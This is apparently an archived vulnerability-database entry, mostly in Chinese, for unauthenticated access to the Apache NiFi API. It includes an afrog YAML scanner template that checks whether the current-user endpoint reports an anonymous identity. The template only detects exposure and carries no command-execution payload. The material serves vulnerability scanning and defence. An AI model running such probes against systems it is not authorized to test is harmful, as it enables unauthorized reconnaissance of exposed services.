---
title: 'nifi-api-unauthorized-access: Apache Nifi Api Unauthorized Access'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Nifi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/nifi-api-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/7KIfUAPtDUcG6FkQWmp5PsQqeIvd-8BaROcOp3tvnmi8xoizWuDgxSAdmfy__ZEzwW228QTcEILRh5wssCMPDWSZh2gP6Q5IzcRl
references:
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+34
- https://mygit.osfipin.com/release/52862273
- https://www.ddosi.org/xray-pro-2/
- https://www.ddosi.org/afrog/
- https://blog.csdn.net/xuandao_ahfengren/article/details/110811302
- https://stackoverflow.com/questions/76082357/ni-fi-api-unauthorized
- https://community.cloudera.com/t5/Support-Questions/Apache-Nifi-Rest-Api-Authorization/m-p/383694/highlight/true
- https://nifi.apache.org/docs/nifi-docs/html/administration-guide.html
- https://issues.apache.org/jira/browse/NIFI-12317
- https://nifi.apache.org/docs/nifi-docs/rest-api/index.html
- https://gitextract.com/qi4L/qscan
---

# nifi-api-unauthorized-access: Apache Nifi Api Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7KIfUAPtDUcG6FkQWmp5PsQqeIvd-8BaROcOp3tvnmi8xoizWuDgxSAdmfy__ZEzwW228QTcEILRh5wssCMPDWSZh2gP6Q5IzcRl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Nifi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache NiFi Api未授权访问导致命令执行

## PoC

```yaml
id: nifi-api-unauthorized-access

info:
  name: Apache Nifi Api Unauthorized Access
  author: wulalalaaa
  severity: high
  verified: false
  description: |-
    Apache NiFi Api未授权访问导致命令执行
  reference:
    - https://nifi.apache.org/docs/nifi-docs/rest-api/index.html
  tags: apache,nifi,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /nifi-api/flow/current-user
    expression: response.status == 200 && response.headers["content-type"].contains("json") && response.body.bcontains(b"\"identity\":\"anonymous\",\"anonymous\":true")
expression: r0()
```

独立文件：[`pocs/2025/2025_nifi-api-unauthorized-access-apache-nifi-api-unauthorized-access.yaml`](../../pocs/2025/2025_nifi-api-unauthorized-access-apache-nifi-api-unauthorized-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/nifi-api-unauthorized-access.yaml
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+34
- https://mygit.osfipin.com/release/52862273
- https://www.ddosi.org/xray-pro-2/
- https://www.ddosi.org/afrog/
- https://blog.csdn.net/xuandao_ahfengren/article/details/110811302
- https://stackoverflow.com/questions/76082357/ni-fi-api-unauthorized
- https://community.cloudera.com/t5/Support-Questions/Apache-Nifi-Rest-Api-Authorization/m-p/383694/highlight/true
- https://nifi.apache.org/docs/nifi-docs/html/administration-guide.html
- https://issues.apache.org/jira/browse/NIFI-12317
- https://nifi.apache.org/docs/nifi-docs/rest-api/index.html
- https://gitextract.com/qi4L/qscan
